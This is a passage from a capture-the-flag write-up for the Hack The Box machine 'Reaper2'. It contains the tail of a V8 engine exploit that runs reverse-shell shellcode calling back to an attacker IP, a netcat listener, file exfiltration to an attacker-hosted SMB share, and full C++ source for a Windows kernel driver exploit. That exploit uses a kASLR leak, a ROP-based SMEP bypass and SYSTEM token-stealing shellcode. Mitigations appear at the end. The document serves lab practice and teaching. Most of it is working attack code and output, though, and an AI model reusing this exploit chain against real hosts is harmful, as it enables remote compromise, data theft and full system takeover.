let jump_table_start = ftoi(aar(wasmInstance_addr + 0x47n));
console.log('[+] Jump table start: ' + hex(jump_table_start));
console.log('[+] Writing to: ' + hex(jump_table_start + 0x81an));

aaw(wasmInstance_addr + 0x47n, jump_table_start + 0x81an);

setTimeout(function(){
    main();
}, 5000);
```

### 5.4 What the Script Actually Does, Line by Line

- `ftoi` and `itof` convert between float and BigInt representations using a shared 8-byte buffer. V8 stores tagged pointers and can be tricked into treating them as floats.
- **Phase 1:** `receiver` is filled with 32 elements so its internal table is at capacity. The `other.keys` override is the attacker-controlled JavaScript callback that runs inside `symmetricDifference`. It creates `fake_arr_struct = [1.1, 2.2, 3.3]`, then `receiver.add(32)` forces the Set to grow, which reallocates the table and frees the old one. `obj_arr` is also created here for later use as the `addrof` backing array. The callback returns a valid iterator so V8 doesn't throw before hitting the bug.
- **Phase 2:** `map`, `properties`, `elements`, and `length` are the fields of a fake `JSArray` structure. `map = 0x18ed71` identifies a `PACKED_DOUBLE_ELEMENTS` array. `properties = 0x6cd` is the canonical empty FixedArray. Writing them into `fake_arr_struct[1]` and `[2]` overlays the freed memory with the fake array structure. The `0x10` deletes decrement the stale table's `elements` field until `result.size` returns the fake array.
- **Phase 3:** `aar(addr)` and `aaw(addr, value)` adjust `fake_arr_struct[2]` (the fake array's `elements` pointer) to `addr - 8` and then read or write `fake_arr[0]`. This is our arbitrary read/write primitive.
- **Phase 4:** The marker `0x4141414141414141` is written into `fake_arr_struct[0]`. A memory scan from `0x4a000` finds the marker, revealing the address of `fake_arr_struct`. Then `obj_arr[0] = fake_arr` stores the tagged pointer, and another scan finds the address of `obj_arr`. Both addresses are logged.
- **Phase 5:** `addrof(obj)` places `obj` in `obj_arr[0]` and reads back the address, giving a full address-of primitive.
- **Phase 6:** The `sc` array is the WASM module we generated. It contains the Windows x64 reverse shell shellcode encoded inside `f64.const` instructions. `wasmInstance_addr = addrof(wasmInstance)` gives the address of the WASM instance. `jump_table_start = aar(wasmInstance_addr + 0x47)` reads the jump table pointer. `aaw(wasmInstance_addr + 0x47, jump_table_start + 0x81a)` overwrites the jump table entry to point to the shellcode. After 5 seconds, `main()` is called, execution jumps to the shellcode, and the shellcode connects back to `10.10.15.202:4444`.

---

## Phase 6, Foothold as the Web User

### 6.1 Catching the Reverse Shell

```bash
nc -lvnp 4444
```

<details>
<summary><strong>Full Output</strong></summary>

```
Listening on 0.0.0.0 4444
Connection received on 10.129.77.47 58247
Microsoft Windows [Version 10.0.20348.4171]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
reaper2\www

C:\Windows\system32>
```
</details>

The exploit gave us a reverse shell as `reaper2\www`, the IIS application pool identity.

### 6.2 User Flag

```cmd
type C:\Users\www\Desktop\user.txt
```

**Full Output:**
```
a9d4d1826663************************
```

---

## Phase 7, Exfiltrating the Kernel Driver

**Objective:** get `Reaper.sys` and `ntoskrnl.exe` off the target for offline reverse engineering.

### 7.1 Standing Up an Attacker SMB Server

```bash
mkdir -p ~/Desktop/Reaper/smb
cd ~/Desktop/Reaper/smb
impacket-smbserver -smb2support amra .
```

**Output:**
```
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Config file parsed
[*] Callback added for UUID ...
```

### 7.2 Copying the Files from the Reverse Shell

```cmd
C:\Windows\system32>cd C:\dev
C:\dev>copy Reaper.sys \\10.10.15.202\amra\Reaper.sys
        1 file(s) copied.

C:\dev>copy C:\Windows\System32\ntoskrnl.exe \\10.10.15.202\amra\ntoskrnl.exe
        1 file(s) copied.

C:\dev>
```

We now had `Reaper.sys` and `ntoskrnl.exe` on our attacker box.

---

## Phase 8, Reverse Engineering & Symbol Resolution

### 8.1 Downloading the Matching PDB

```bash
cd ~/Desktop/Reaper/smb
source ~/Desktop/Reaper/venv/bin/activate
pdbdownload -f ntoskrnl.exe -S /tmp/pdb
```

**Full Output:**
```
pdbdownload v1.3 - by @podalirius_

[>] Downloading https://msdl.microsoft.com/download/symbols/ntkrnlmp.pdb/3F88832AEFD85F18E5C02AB91E78C47C1/ntkrnlmp.pdb
Downloading ntkrnlmp.pdb ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
total 11788
drwxrwxr-x  2 hyena hyena       60 Dec  6 16:44 .
drwxrwxrwt 22 root  root      1620 Dec  6 16:44 ..
-rw-rw-r--  1 hyena hyena 12070912 Dec  6 16:44 ntkrnlmp.pdb
/tmp/pdb/ntkrnlmp.pdb: MSVC program database ver 7.00, 4096*2947 bytes
```

### 8.2 Resolving Gadget Offsets

`ropper` against `ntoskrnl.exe`, cross-referenced with the symbols from the downloaded PDB, confirmed the following offsets for build 20348:

| Symbol / Gadget | Offset |
|---|---|
| `KiSystemCall64` | `0x442e00` |
| `MiGetPteAddress` | `0x3412a4` |
| Stack pivot (`mov esp, 0x48000000; add esp, 0x28; ret`) | `0x227b40` |
| `pop rcx; ret` | `0x209cff` |
| `mov byte ptr [rax], cl; ret` | `0x453b0f` |
| `wbinvd; ret` | `0x3936c0` |

The initial write-up this box is based on uses a stack pivot to `0x48000000`, with a fake stack allocated via `VirtualAlloc` and locked with `VirtualLock`.

---

## Phase 9, Privilege Escalation: Reaper.sys Kernel Exploit

### 9.1 Exploit Overview

The kernel exploit opens a handle to `\\.\Reaper`, reads the LSTAR MSR to defeat kASLR, allocates RWX shellcode, allocates a fake stack, builds a ROP chain that marks the shellcode page as kernel-owned to bypass SMEP, then triggers the driver's `IOCTL_BOOST_THREAD` to call a stack pivot gadget. The ROP chain flushes the TLB, jumps to the shellcode, and the shellcode steals the SYSTEM token from process PID 4, copies it into our process, and returns cleanly to user mode.

### 9.2 The Full Exploit Source

Compiled as C++ (the write-up this is based on uses the `using` keyword for the function-pointer typedef).

```cpp
// Reaper2 Kernel Exploit
// Target: Windows Server 2022 (build 20348)
// Compile: x86_64-w64-mingw32-g++ -o priv.exe priv.cpp -lsapi

#include <stdio.h>
#include <windows.h>
#include <psapi.h>

typedef ULONGLONG QWORD;
typedef QWORD* PQWORD;

#define SystemHandleInformation 0x10
#define SystemHandleInformationSize 1024 * 1024 * 2

using fNtQuerySystemInformation = NTSTATUS(WINAPI*)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object;
    ULONG  GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, *PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, *PSYSTEM_HANDLE_INFORMATION;

QWORD getSystemEProcess() {
    ULONG returnLength = 0;
    fNtQuerySystemInformation NtQuerySystemInformation =
        (fNtQuerySystemInformation)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQuerySystemInformation");
    PSYSTEM_HANDLE_INFORMATION handleTableInformation =
        (PSYSTEM_HANDLE_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, SystemHandleInformationSize);
    NtQuerySystemInformation(SystemHandleInformation, handleTableInformation, SystemHandleInformationSize, &returnLength);
    SYSTEM_HANDLE_TABLE_ENTRY_INFO handleInfo = handleTableInformation->Handles[0];
    return (QWORD)handleInfo.Object;
}

#define IOCTL_SET_THREAD   CTL_CODE(0x8000, 0x800, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_FREE_THREAD  CTL_CODE(0x8000, 0x801, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_BOOST_THREAD CTL_CODE(0x8000, 0x802, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_READ_MSR     CTL_CODE(0x8000, 0x803, METHOD_NEITHER, FILE_ANY_ACCESS)
#define IOCTL_WRITE_MSR    CTL_CODE(0x8000, 0x804, METHOD_NEITHER, FILE_ANY_ACCESS)

typedef void (*FunctionPointer)();

typedef struct {
    int Magic;
    ULONG ThreadId;
    int Priority;
    FunctionPointer Callback;
    DWORD MsrReg;
    void* MsrValBuf;
} ThreadData;

QWORD msrRead(DWORD reg, HANDLE hDriver) {
    DWORD bytesWritten;
    DWORD threadId = GetCurrentThreadId();
    ThreadData data;
    data.Magic = 0x6a55cc9e;
    data.ThreadId = threadId;
    data.Priority = 10;
    data.MsrReg = reg;
    LPVOID valBuffer = VirtualAlloc(NULL, 0x8, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    data.MsrValBuf = valBuffer;

    if (!DeviceIoControl(hDriver, IOCTL_SET_THREAD, &data, sizeof(data), NULL, 0, &bytesWritten, NULL)) {
        printf("Error: IOCTL_SET_THREAD (%u)\n", GetLastError());
    }
    if (!DeviceIoControl(hDriver, IOCTL_READ_MSR, &data, sizeof(data), NULL, 0, &bytesWritten, NULL)) {
        printf("Error: IOCTL_READ_MSR (%u)\n", GetLastError());
    }
    return *((QWORD*)valBuffer);
}

BYTE sc[256] = {
    0x90, 0x90, 0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00, 0x48,
    0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00, 0x49, 0x89, 0xc0, 0x4d,
    0x8b, 0x80, 0x48, 0x04, 0x00, 0x00, 0x49, 0x81, 0xe8, 0x48,
    0x04, 0x00, 0x00, 0x4d, 0x8b, 0x88, 0x40, 0x04, 0x00, 0x00,
    0x49, 0x83, 0xf9, 0x04, 0x75, 0xe5, 0x49, 0x8b, 0x88, 0xb8,
    0x04, 0x00, 0x00, 0x80, 0xe1, 0xf0, 0x48, 0x89, 0x88, 0xb8,
    0x04, 0x00, 0x00, 0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01,
    0x00, 0x00, 0x66, 0x8b, 0x88, 0xe4, 0x01, 0x00, 0x00, 0x66,
    0xff, 0xc1, 0x66, 0x89, 0x88, 0xe4, 0x01, 0x00, 0x00, 0x48,
    0x8b, 0x90, 0x90, 0x00, 0x00, 0x00, 0x48, 0x8b, 0x8a, 0x68,
    0x01, 0x00, 0x00, 0x4c, 0x8b, 0x9a, 0x78, 0x01, 0x00, 0x00,
    0x48, 0x8b, 0xa2, 0x80, 0x01, 0x00, 0x00, 0x48, 0x8b, 0xaa,
    0x58, 0x01, 0x00, 0x00, 0x31, 0xc0, 0x0f, 0x01, 0xf8, 0x48,
    0x0f, 0x07, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff
};

int main() {
    DWORD bytesWritten;

    HANDLE hDriver = CreateFileW(L"\\\\.\\Reaper", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDriver == INVALID_HANDLE_VALUE) {
        printf("[!] Error opening driver: %d\n", GetLastError());
        exit(1);
    }
    printf("[>] Opened handle to Reaper Driver\n");

    DWORD LSTAR_BASE_OFFSET = 0x442e00;
    QWORD IA32_LSTAR = msrRead(0xC0000082, hDriver);
    printf("[*] IA32_LSTAR: %llx (nt!KiSystemCall64)\n", IA32_LSTAR);
    QWORD ntBase = IA32_LSTAR - LSTAR_BASE_OFFSET;
    printf("[>] nt!Base: %p\n", ntBase);

    LPVOID shellcode = VirtualAlloc(NULL, 256, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    RtlCopyMemory(shellcode, sc, 256);

    QWORD STACK_PIVOT_ADDR = 0x48000000;
    QWORD STACK_PIVOT_GADGET = ntBase + 0x227b40;
    QWORD POP_RCX            = ntBase + 0x209cff;

    int index = 0;
    QWORD stackAddr = STACK_PIVOT_ADDR - 0x1000;
    LPVOID kernelStack = VirtualAlloc((LPVOID)stackAddr, 0x14000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!VirtualLock(kernelStack, 0x14000)) {
        printf("[!] VirtualLock failed: %d\n", GetLastError());
    } else {
        printf("[+] Allocated fake stack: 0x%p\n", kernelStack);
    }

    RtlFillMemory((LPVOID)STACK_PIVOT_ADDR, 0x28, '\x90');

    QWORD* rop = (QWORD*)((QWORD)STACK_PIVOT_ADDR + 0x28);
    *(rop + index++) = POP_RCX;
    *(rop + index++) = (QWORD)shellcode;
    *(rop + index++) = ntBase + 0x3412A4;
    *(rop + index++) = POP_RCX;
    *(rop + index++) = 0x63;
    *(rop + index++) = ntBase + 0x453b0f;
    *(rop + index++) = ntBase + 0x3936c0;
    *(rop + index++) = (QWORD)shellcode;

    DWORD threadId = GetCurrentThreadId();
    ThreadData data;
    data.Magic = 0x6a55cc9e;
    data.ThreadId = threadId;
    data.Priority = 10;
    data.Callback = (FunctionPointer)STACK_PIVOT_GADGET;

    printf("[>] Setting thread\n");
    if (!DeviceIoControl(hDriver, IOCTL_SET_THREAD, &data, sizeof(data), NULL, 0, &bytesWritten, NULL)) {
        printf("[!] IOCTL_SET_THREAD failed: %u\n", GetLastError());
    }

    printf("[>] Stack pivot: %llx\n", STACK_PIVOT_GADGET);
    printf("[>] Pop gadget: %llx\n", POP_RCX);
    printf("[>] Fake stack: %llx\n", kernelStack);

    system("pause");

    printf("[>] Boosting thread...\n");
    if (!DeviceIoControl(hDriver, IOCTL_BOOST_THREAD, &data, sizeof(data), NULL, 0, &bytesWritten, NULL)) {
        printf("[!] IOCTL_BOOST_THREAD failed: %u\n", GetLastError());
    }

    printf("[>] Enjoy your SYSTEM shell!\n");
    system("cmd.exe");
    return 0;
}
```

### 9.3 Compiling the Exploit

```bash
cd ~/Desktop/Reaper
mv priv.c priv.cpp
x86_64-w64-mingw32-g++ -o priv.exe priv.cpp -lsapi
```

**Output:**
```
┌──(hyena㉿hyena)-[~/Desktop/Reaper]
└─$ ls -la ~/Desktop/Reaper/priv.exe
file ~/Desktop/Reaper/priv.exe
-rwxrwxr-x 1 hyena hyena 272818 Dec  6 16:47 /home/hyena/Desktop/Reaper/priv.exe
/home/hyena/Desktop/Reaper/priv.exe: PE32+ executable for MS Windows 5.02 (console), x86-64, 18 sections
```

### 9.4 Delivering the Binary

We copied it to the SMB share, both as `.exe` and as `.txt` (to avoid AV/extension filtering issues when fetching it back over SMB):

```bash
cp ~/Desktop/Reaper/priv.exe ~/Desktop/Reaper/smb/
cp ~/Desktop/Reaper/priv.exe ~/Desktop/Reaper/smb/priv.txt
```

Verified from the reverse shell:

```cmd
C:\dev>dir \\10.10.15.202\amra\
 Volume in drive \\10.10.15.202\amra has no label.
 Volume Serial Number is ABCD-EFAA

 Directory of \\10.10.15.202\amra

12/06/2026  03:54 AM           272,818 priv.txt
12/06/2026  03:54 AM           272,818 priv.exe
04/28/2024  04:27 AM             8,944 Reaper.sys
10/01/2025  02:20 PM        11,597,256 ntoskrnl.exe
               4 File(s)     12,151,836 bytes
               0 Dir(s)  15,207,469,056 bytes free
```

We copied the `.txt` version to a writable local directory and ran it:

```cmd
C:\dev>copy \\10.10.15.202\amra\priv.txt C:\temp\priv.exe
        1 file(s) copied.

C:\dev>dir C:\temp\priv.exe
12/06/2026  04:XX PM           272818 priv.exe
               1 File(s)         272818 bytes

C:\dev>C:\temp\priv.exe
```

### 9.5 Exploit Execution

**Output up to the pause:**
```
[>] Opened handle to Reaper Driver
[*] IA32_LSTAR: fffff80741a42e00 (nt!KiSystemCall64)
[>] nt!Base: fffff80741600000
[+] Allocated fake stack: 0x0000000047fff000
[>] Setting thread
[>] Stack pivot: fffff80741827b40
[>] Pop gadget: fffff80741809cff
[>] Fake stack: 0x0000000047fff000
Press any key to continue . . .
```

After pressing Enter:

```
[>] Boosting thread...
[>] Enjoy your SYSTEM shell!

Microsoft Windows [Version 10.0.20348.4171]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system
```

We were SYSTEM.

### 9.6 Root Flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

**Full Output:**
```
a2dec543e541****************
```

<img src="../poc/Reaper_pwned.png" alt="Reaper2 machine pwned confirmation" width="400">

### 9.7 What the Kernel Exploit Actually Does (Detailed Explanation)

The kernel exploit has six logical phases.

**Phase 1 — Open the driver handle.** `CreateFileW(L"\\\\.\\Reaper", ...)` obtains a handle to the vulnerable kernel driver. If `CreateFileW` fails, the driver is not loaded or not accessible; on Reaper2 the driver is loaded, so this succeeds.

**Phase 2 — Defeat kASLR by reading LSTAR.** The driver exposes `IOCTL_READ_MSR` (CTL_CODE `0x8003`). We call it with `MsrReg = 0xC0000082`, the IA32_LSTAR MSR. The LSTAR register always contains the address of `KiSystemCall64` inside `ntoskrnl.exe`. Since `KiSystemCall64` is at a fixed offset of `0x442e00` from the kernel base, `ntBase = LSTAR - 0x442e00` gives us the kernel base, defeating kASLR.

**Phase 3 — Allocate executable shellcode.** We allocate 256 bytes with `VirtualAlloc(..., PAGE_EXECUTE_READWRITE)` and copy our token-stealing shellcode into it. This page is executable in user mode, so DEP does not block us.

**Phase 4 — Build the fake stack and ROP chain.** We allocate a fake stack at `0x48000000` with `VirtualAlloc(0x47fff000, 0x14000, PAGE_READWRITE)` and `VirtualLock` it so it cannot be paged out. We fill the first `0x28` bytes with `NOP` (`0x90`) to account for the `add esp, 0x28` in the stack pivot gadget. Starting at `0x48000028` we lay out the ROP chain:

1. `POP_RCX` (address `ntBase + 0x209cff`).
2. The shellcode address.
3. `MiGetPteAddress` (address `ntBase + 0x3412a4`) — takes the shellcode address in `RCX`, returns the PTE address in `RAX`.
4. `POP_RCX`.
5. `0x63` — a value whose low byte clears the User/Supervisor bit (bit 2) in the PTE, marking the page as kernel-owned.
6. `mov byte ptr [rax], cl; ret` (address `ntBase + 0x453b0f`) — writes `0x63` to the PTE.
7. `wbinvd; ret` (address `ntBase + 0x3936c0`) — flushes the TLB so the new permissions take effect.
8. The shellcode address — this is the `ret` target that jumps into the shellcode.

**Phase 5 — Trigger the vulnerable IOCTL.** We build a `ThreadData` with `Magic = 0x6a55cc9e` (the driver checks this magic), `ThreadId = GetCurrentThreadId()`, `Priority = 10`, and most importantly `Callback = STACK_PIVOT_GADGET` (`ntBase + 0x227b40`, which is `mov esp, 0x48000000; add esp, 0x28; ret`). We call `IOCTL_SET_THREAD` to set this data, then `system("pause")` so we can observe the moment of exploitation, then `IOCTL_BOOST_THREAD`. The driver validates the magic, then calls our callback in kernel mode. The stack pivot sets `ESP` to `0x48000000`, adds `0x28`, and `ret` starts executing our ROP chain.

**Phase 6 — Shellcode steals the SYSTEM token.** The shellcode executes in kernel mode with the following logic:

- `mov rax, qword ptr gs:[0x188]` — read the current `KTHREAD`.
- `mov rax, [rax + 0xb8]` — read the current process (`_EPROCESS`) from the `KTHREAD`.
- `mov r8, rax` — save the current process.
- `mov r8, [r8 + 0x448]` — read `ActiveProcessLinks.Flink` (the next process in the list).
- `sub r8, 0x448` — convert the `LIST_ENTRY` back to the containing `_EPROCESS` (container_of trick).
- `mov r9, [r8 + 0x440]` — read `UniqueProcessId`.
- `cmp r9, 4; jne loop_start` — if the PID is not 4 (SYSTEM), go to the next process.
- `mov rcx, [r8 + 0x4b8]` — read SYSTEM's token.
- `and cl, 0xf0` — clear the low privilege bits.
- `mov [rax + 0x4b8], rcx` — copy SYSTEM's token into our process. This is the privilege escalation.
- The rest of the shellcode re-enables APCs, restores `RCX`, `R11`, `RSP`, and `RBP` from the `TrapFrame`, sets `rax = 0` (`STATUS_SUCCESS`), does `swapgs`, and executes `sysretq` — returning cleanly to user mode without a BSOD.

**Why the stack pivot address `0x48000000`?** It is page-aligned, it is a user-mode address that we control, and the pivot gadget hard-codes it. On a different build this address might conflict with existing mappings, requiring a different gadget or address. On Reaper2 with build 20348, `0x48000000` is safe, and the fake stack allocated at `0x47fff000` with a size of `0x14000` bytes covers `0x47fff000` to `0x48113000`.

**Why `wbinvd`?** The `wbinvd` instruction flushes the entire TLB. After modifying the PTE to clear the User/Supervisor bit, the CPU might still have stale TLB entries for that page. `wbinvd` forces the CPU to reload the page permissions, so the SMEP bypass takes effect immediately.

**Why the `TrapFrame` restore?** When the kernel transitions from user mode to kernel mode, it saves user registers in a `TrapFrame` on the kernel stack. If the shellcode simply `ret`-ed back, the kernel would resume with incorrect state and crash (BSOD). By reading `KTHREAD + 0x90` to get the `TrapFrame` pointer, then restoring `RCX`, `R11`, `RSP`, and `RBP` from the `TrapFrame`, the shellcode simulates a clean return from the system call. `swapgs` restores the user-mode GS base, and `sysretq` performs the syscall return. This is why the exploit does not blue-screen the target.

---

## Complete Attack Chain

```
Null-session SMB listing on software$
        ↓
Dev share leaks Reaper.sys, kernel32.dll, d8.exe, snapshot_blob.bin
        ↓
RPC dump (305 endpoints) confirms no coercion primitive is available
        ↓
Reaper2 Calculator (port 80) is a Server-Side JS Injection point into d8
        ↓
version() confirms V8 12.2.0 (candidate)
        ↓
d8 sandbox enumerated: write()/WebAssembly available, no os.system
        ↓
Harmony Set Methods type confusion (symmetricDifference use-after-free)
        ↓
Fake JSArray overlay → aar/aaw arbitrary read/write primitive
        ↓
addrof() + WASM jump-table overwrite → shellcode execution
        ↓
Reverse shell as reaper2\www → user flag
        ↓
Reaper.sys + ntoskrnl.exe exfiltrated via attacker SMB server
        ↓
PDB symbol resolution confirms ROP gadget offsets for build 20348
        ↓
IOCTL_READ_MSR (IA32_LSTAR) leaks kernel base, defeating kASLR
        ↓
Fake stack + ROP chain clears SMEP bit on shellcode page via MiGetPteAddress
        ↓
IOCTL_BOOST_THREAD → stack pivot → ROP chain → shellcode executes
        ↓
Shellcode steals SYSTEM token from PID 4, restores TrapFrame, sysretq
        ↓
nt authority\system → root flag
```

---

## Vulnerabilities Found

| # | Vulnerability | CWE / CVE | Severity |
|---|---|---|---|
| 1 | Null-session SMB share (`software$`) exposing development and kernel-debugging artifacts | CWE-200 | High |
| 2 | Server-Side JavaScript Injection into a bare V8 `d8` shell via a web-exposed "calculator" | CWE-94 | Critical |
| 3 | Use-after-free / type confusion in V8 Harmony Set methods (`symmetricDifference` and related) | CWE-416 | Critical |
| 4 | WASM jump-table overwrite enabling arbitrary native code execution from the V8 sandbox | CWE-787 | Critical |
| 5 | Custom kernel driver (`Reaper.sys`) exposing unauthenticated IOCTLs for arbitrary MSR read and attacker-controlled callback execution in kernel mode | CWE-269 | Critical |
| 6 | SMB signing enabled but not required (positive control gap, noted) | — | Medium |

---

## Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning and service identification |
| `smbclient` | Null-session SMB share enumeration and file retrieval |
| `impacket-rpcdump` | RPC endpoint enumeration, coercion-primitive triage |
| `curl` | Fetching and inspecting the web application |
| V8 `d8` sandbox (via the web app) | Delivery vector for the engine exploit |
| Custom JavaScript (V8 Harmony Set exploit) | Sandbox escape and WASM-based RCE |
| `nc` | Reverse shell listener |
| `impacket-smbserver` | Attacker-hosted SMB share for exfiltration and tool delivery |
| `pdbdownload` | Downloading the matching `ntkrnlmp.pdb` symbol file |
| `ropper` | Gadget discovery in `ntoskrnl.exe` |
| `x86_64-w64-mingw32-g++` | Cross-compiling the kernel exploit to a Windows PE |
| Custom C++ (`priv.cpp`) | Kernel driver exploitation, SMEP bypass, token theft |

---

## Final Flags

**User Flag:** `a9d4d1826663************************`
**Root Flag:** `a2dec543e541****************`

> HTB flags are dynamic — if the machine is reset, re-read the flags from the fresh instance before recording them.

---

## Mitigations

1. **Lock down null-session SMB access.** `software$` should not be readable without authentication; development and kernel-debugging artifacts (driver binaries, symbol-relevant PE files, V8 build output) should never sit on a guest-accessible share.
2. **Never expose a raw script engine to untrusted input.** The "calculator" should not evaluate arbitrary JavaScript in a bare `d8` shell; if dynamic expression evaluation is required, use a hardened, sandboxed arithmetic parser with no access to `write`, `read`, `WebAssembly`, or other engine internals.
3. **Keep the V8 engine current.** Pin and regularly update the embedded V8 build; the Harmony Set methods use-after-free is a known, patched Chromium bug — running a `(candidate)` build in production leaves known-exploitable code reachable.
4. **Disable or restrict WebAssembly** in any embedded JavaScript engine that processes untrusted input; WASM instances provide a convenient native-code execution primitive once memory corruption is achieved.
5. **Remove or heavily restrict custom kernel drivers** like `Reaper.sys` from production/externally reachable hosts. Any driver that exposes IOCTLs for raw MSR read/write or arbitrary callback registration is a direct kernel code-execution primitive for any user-mode process that can open a handle to it.
6. **Enforce SMB signing** (require, not just enable) domain-wide to close the relay precondition identified during reconnaissance.
7. **Apply the principle of least privilege to the IIS application pool identity** (`reaper2\www`); segregate it from access to `C:\dev` and other directories containing sensitive build artifacts.
8. **Monitor for anomalous kernel driver IOCTL calls** and unexpected `DeviceIoControl` traffic to non-standard devices such as `\\.\Reaper`, as well as unexpected outbound SMB connections initiated by server processes (useful for catching both this exfiltration path and generic coercion attacks).
